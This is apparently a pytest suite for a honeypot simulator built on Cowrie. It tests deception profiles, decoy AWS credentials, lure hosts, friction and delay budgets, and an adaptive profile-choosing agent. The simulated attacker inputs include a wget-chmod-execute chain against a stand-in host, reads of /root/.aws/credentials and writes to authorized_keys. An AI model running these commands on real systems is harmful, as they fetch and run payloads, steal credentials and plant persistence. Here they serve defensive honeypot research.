"""Phase 13C: the simulator cdp-adaptive-sim-v1 (D-312). [IMPL] Every number it produces is [SIM]."""
from __future__ import annotations

import ast
import json
import random
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "scripts" / "phase13c"))
sys.path.insert(0, str(ROOT / "cowrie" / "extension"))
import cdpdeception_core as dc  # noqa: E402
import sim as S  # noqa: E402
from ai_core.adaptive.agent import REWARD_VERSION, AdaptiveAgent, AgentConfig  # noqa: E402


@pytest.fixture(scope="module")
def world():
    return S.World.load()


def shell(world, profile=None):
    events = []
    sh = S.SimShell("sid000000001", "10.77.10.10", world.stock, world.content, 7, lambda t, o: events.append((t, o)))
    sh.now = S.EPOCH
    if profile:
        sh.apply(profile, "d-1", 1, S.EPOCH)
    return sh, events


def run_line(sh, text, t=None):
    return sh.line(text, S.EPOCH + 10 if t is None else t, random.Random(0))[0]


def kinds(events):
    return [o["eventid"] for _t, o in events]


def test_extension_version_matches_the_extension():
    import cdpcontrol_core
    assert S.EXTENSION_VERSION == cdpcontrol_core.EXTENSION_VERSION


def test_the_simulator_opens_no_connection():
    tree = ast.parse((ROOT / "scripts/phase13c/sim.py").read_text())
    names = {a.name.split(".")[0] for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names}
    names |= {n.module.split(".")[0] for n in ast.walk(tree) if isinstance(n, ast.ImportFrom) and n.module}
    assert not names & {"socket", "http", "urllib", "ssl", "asyncio", "subprocess", "requests"}


def test_episodes_are_deterministic_and_rows_are_phase7_rows(world):
    spec = S.EpisodeSpec("P3", 11, "val")
    a = S.run_episode(world, spec, policy=S.Policy("random", seed=1), keep_events=True)
    b = S.run_episode(world, spec, policy=S.Policy("random", seed=1), keep_events=True)
    assert json.dumps(a, sort_keys=True, default=str) == json.dumps(b, sort_keys=True, default=str)
    types = [r["source_event_type"] for r in a["events"]]
    assert types[:2] == ["cowrie.session.connect", "cowrie.login.success"] and "cowrie.session.closed" in types
    cmds = [r for r in a["events"] if r["source_event_type"] == "cowrie.command.input"]
    assert all(r["is_command_input"] == 1 and isinstance(r["timestamp_us"], int) for r in cmds)
    assert [r["command"] for r in cmds] == [x["text"] for x in a["lines"] if x["kind"] == "cmd"]
    assert all(u["reward_version"] == REWARD_VERSION for u in a["updates"])
    assert a["return"] == pytest.approx(sum(u["reward"] for u in a["updates"]))
    assert a["label"] == "[SIM]"


def test_network_answers_come_from_the_extension_core(world):
    sh, ev = shell(world)
    out = run_line(sh, "curl http://h.example/x")
    assert out == dc.net_offline("curl", ["http://h.example/x"], "x").stderr
    assert kinds(ev)[-1] == dc.EV_NET_BLOCKED and ev[-1][1]["mode"] == "offline"
    sh, ev = shell(world, "SAFE_BASELINE")
    assert run_line(sh, "wget http://h.example/x") == "-bash: wget: command not found\n"
    assert dc.EV_NET_BLOCKED in kinds(ev) and "cowrie.command.failed" in kinds(ev)


def test_profile_b_simulates_download_and_execution(world):
    sh, ev = shell(world, "PROFILE_B")
    run_line(sh, "cd /tmp")
    out = run_line(sh, "wget http://dl1.kitz.example/bins.sh")
    assert "saved [" in out and sh.fs.isfile("/tmp/bins.sh")
    assert run_line(sh, "chmod +x bins.sh") == "" and run_line(sh, "./bins.sh") == ""
    assert kinds(ev)[-1] == dc.EV_EXEC_SIMULATED and ev[-1][1]["source_url"] == "http://dl1.kitz.example/bins.sh"


def test_decoys_appear_with_profile_d_and_report_each_operation_once(world):
    sh, ev = shell(world)
    assert "No such file" in run_line(sh, "cat /root/.aws/credentials")
    sh.apply("PROFILE_D", "d-2", 5, S.EPOCH + 20)
    assert "cdpdecoy" in run_line(sh, "cat /root/.aws/credentials", S.EPOCH + 30)
    run_line(sh, "cat /root/.aws/credentials", S.EPOCH + 31)
    run_line(sh, "head -n 2 /root/.aws/credentials", S.EPOCH + 32)
    acc = [o for _t, o in ev if o["eventid"] == dc.EV_DECOY_ACCESS]
    assert [(o["decoy_id"], o["operation"]) for o in acc] == [("D-AWS", "cat"), ("D-AWS", "head")]
    assert all(o["decision_id"] == "d-2" and o["profile"] == "PROFILE_D" for o in acc)


def test_breadcrumbs_lure_dialog_and_the_hosts_inconsistency(world):
    sh, ev = shell(world)
    hosts_before = run_line(sh, "cat /etc/hosts")
    sh.apply("PROFILE_E", "d-3", 6, S.EPOCH + 20)
    assert dc.EV_INCONSISTENCY in kinds(ev)                       # /etc/hosts was read before it grew
    assert "db-prod-01.corp.internal" in run_line(sh, "cat /etc/hosts", S.EPOCH + 30)
    assert "db-prod-01" not in hosts_before
    out = run_line(sh, "ssh admin@db-prod-01", S.EPOCH + 40)
    assert out.endswith("admin@db-prod-01's password: ") and kinds(ev)[-1] == dc.EV_LURE_FOLLOWED
    r = random.Random(0)
    assert "please try again" in sh.answer("a", S.EPOCH + 41, r)[0]
    assert "please try again" in sh.answer("b", S.EPOCH + 42, r)[0]
    assert "Permission denied (publickey,password)" in sh.answer("c", S.EPOCH + 43, r)[0] and sh.dialog is None
    assert sum(k == "cowrie.command.input" for k in kinds(ev)) == 3   # answers are not command inputs


def test_profile_f_refuses_persistence_writes_without_creating_the_file(world):
    sh, ev = shell(world, "PROFILE_F")
    out = run_line(sh, 'echo "k" >> /root/.ssh/authorized_keys')
    assert out == "-bash: /root/.ssh/authorized_keys: Operation not permitted\n"
    assert not sh.fs.isfile("/root/.ssh/authorized_keys") and kinds(ev)[-1] == dc.EV_FRICTION
    assert "Operation not permitted" in run_line(sh, "systemctl enable x.service")
    sh2, _ = shell(world)
    run_line(sh2, "mkdir -p /root/.ssh")
    assert run_line(sh2, 'echo "k" >> /root/.ssh/authorized_keys') == ""
    assert sh2.fs.read("/root/.ssh/authorized_keys") == b"k\n"


def test_profile_c_delays_within_bounds_until_the_budget_is_spent(world):
    sh, ev = shell(world, "PROFILE_C")
    t, ms_list = S.EPOCH + 10, []
    for _ in range(80):
        out, ms = sh.line("echo x", t, random.Random(1))
        ms_list.append(ms)
        t += ms / 1000 + 1
    delays = [o["delay_ms"] for _t, o in ev if o["eventid"] == dc.EV_DELAY_APPLIED]
    assert all(0 <= d <= dc.DELAY_CAP_MS for d in delays) and sum(delays) == dc.DELAY_BUDGET_MS
    assert [o["budget_exhausted"] for _t, o in ev if o["eventid"] == dc.EV_DELAY_APPLIED].count(True) == 2
    assert S.SimController().validate(sh, 4, False, t) == ("rejected", "delay_budget_exhausted")
    assert ms_list[0] >= dc.DELAY_MIN_MS and ms_list[-1] < 100


def test_controller_switch_limit_and_closed_sessions(world):
    sh, _ = shell(world)
    ctl = S.SimController()
    assert ctl.validate(sh, 5, False, S.EPOCH) == ("applied", "profile_applied")      # the opening change
    sh.apply("PROFILE_D", "d", 5, S.EPOCH)
    run_line(sh, "id", S.EPOCH + 1)
    assert ctl.validate(sh, 6, False, S.EPOCH + 9) == ("rejected", "switch_limit")    # 1 command since
    run_line(sh, "id", S.EPOCH + 2)
    assert ctl.validate(sh, 6, False, S.EPOCH + 3) == ("rejected", "switch_limit")    # 3 s since
    assert ctl.validate(sh, 6, False, S.EPOCH + 9) == ("applied", "profile_applied")
    assert ctl.validate(sh, 6, True, S.EPOCH + 9) == ("expired", "session_not_found")
    h = ctl.health()
    assert h["mask"]["SAFE"] == list(range(9)) and h["switch_limit"] == {"min_commands_between_changes": 2,
                                                                         "min_seconds_between_changes": 5}


def test_baseline_policies_follow_phase15_semantics():
    from ai_core.adaptive.state import encode
    st = encode({"stage": "PAYLOAD", "tempo": "UNKNOWN", "last_reaction": "NONE", "engaged": "NO",
                 "profile_family": "BASELINE", "risk": "SAFE"})
    assert S.Policy("rule-v2").select(st, range(9), explore=True)["action"] == 3
    assert S.Policy("rule-v2").select(st, {0, 1}, explore=True)["action"] == 0          # outside P(s): No-op
    assert S.Policy("static-a").select(st, {0, 1, 3}, explore=True)["action"] == 0
    assert S.Policy("static:PROFILE_E").select(st, range(9), explore=True)["action"] == 6
    with pytest.raises(ValueError):
        S.Policy("static:PROFILE_X")


def test_a_learning_agent_updates_in_act_learn(world):
    agent = AdaptiveAgent(AgentConfig(epsilon_start=1.0, seed=3))
    r = S.run_episode(world, S.EpisodeSpec("P1", 2, "train"), policy=agent, mode="act-learn")
    assert agent.updates == len(r["updates"]) > 0 and agent.q


def test_schedule_applies_after_the_kth_line_and_step_events_use_send_windows(world):
    r = S.run_episode(world, S.EpisodeSpec("P2", 4, "val"), policy=None, mode="none", schedule=(2, "PROFILE_G"))
    assert [x["profile"] for x in r["lines"][:3] if "profile" in x] == ["PROFILE_A", "PROFILE_A", "PROFILE_G"]
    assert not r["decisions"] and all("deception_events" in x for x in r["lines"])


@pytest.mark.parametrize("cmd,expected", [("wget", "cowrie.commands.wget"), ("/usr/bin/wget", "cowrie.commands.wget"),
                                          ("nproc", "cowrie.shell.protocol"), ("systemctl", None),
                                          ("./nothing", None)])
def test_stock_resolution(world, cmd, expected):
    assert world.stock.resolve(cmd, S.VFS(world.stock), "/root") == expected


def test_stock_outputs_carry_their_source(world):
    assert world.stock.output(["uname", "-a"])[2].startswith("lab:")
    assert world.stock.output(["df", "-h"])[2].startswith("cowrie-static:")        # a txtcmd ignores arguments
    assert world.stock.output(["frobnicate"])[2] == "unrecorded"
    assert {v["source"].split(":")[0] for v in world.stock.outputs.values()} <= {"lab", "cowrie-static", "declared"}


def test_build_stock_from_a_fake_cowrie_and_fake_transcripts(tmp_path):
    cow = tmp_path / "cowrie"
    (cow / "commands").mkdir(parents=True)
    (cow / "commands" / "wget.py").write_text('commands["/usr/bin/wget"] = Command_wget\ncommands["wget"] = X\n')
    (cow / "data" / "txtcmds" / "usr" / "bin").mkdir(parents=True)
    (cow / "data" / "txtcmds" / "usr" / "bin" / "nproc").write_text("2\n")
    rep = tmp_path / "reports" / "phase13v2"
    rep.mkdir(parents=True)
    (rep / "deception_lab_vm-actions.json").write_text(json.dumps({"raw": {"PROFILE_G": {"before": {
        "uptime": "\x1b[4l up 1 day", "chattr +i /x; echo rc=$?": "rc=0", "cat /etc/hosts": "127.0.0.1 localhost",
        "ls /tmp": "a"}, "after": {"uptime": "busy"}}}}))
    doc = S.build_stock(tmp_path / "reports", cow)
    assert doc["commands"] == {"/usr/bin/nproc": "cowrie.shell.protocol", "/usr/bin/wget": "cowrie.commands.wget",
                               "wget": "cowrie.commands.wget"}
    assert doc["outputs"]["uptime"]["stdout"] == " up 1 day\n" and doc["outputs"]["chattr +i /x"]["exit"] == 0
    assert "ls /tmp" not in doc["outputs"] and doc["files"]["/etc/hosts"]["data"] == "127.0.0.1 localhost\n"
    assert doc["outputs"]["nproc"]["source"] == "cowrie-static:data/txtcmds/usr/bin/nproc"


def test_parse_line_handles_separators_pipes_and_redirections():
    p = S.parse_line('echo "a b" | crontab - ; ls 2>/dev/null && cat x >> y')
    assert [(s, [c.argv for c in pipe]) for s, pipe in p] == [
        (";", [["echo", "a b"], ["crontab", "-"]]), (";", [["ls"]]), ("&&", [["cat", "x"]])]
    assert p[2][1][0].redirects == [(">>", "y")] and p[1][1][0].redirects == []


def test_loading_the_world_leaves_the_classifier_logger_level_alone():
    import logging
    log = logging.getLogger("ai_core.classifier")
    before = log.level
    S.World.load()
    assert log.level == before          # a global change hid log records from later tests (fixed 2026-11-22)
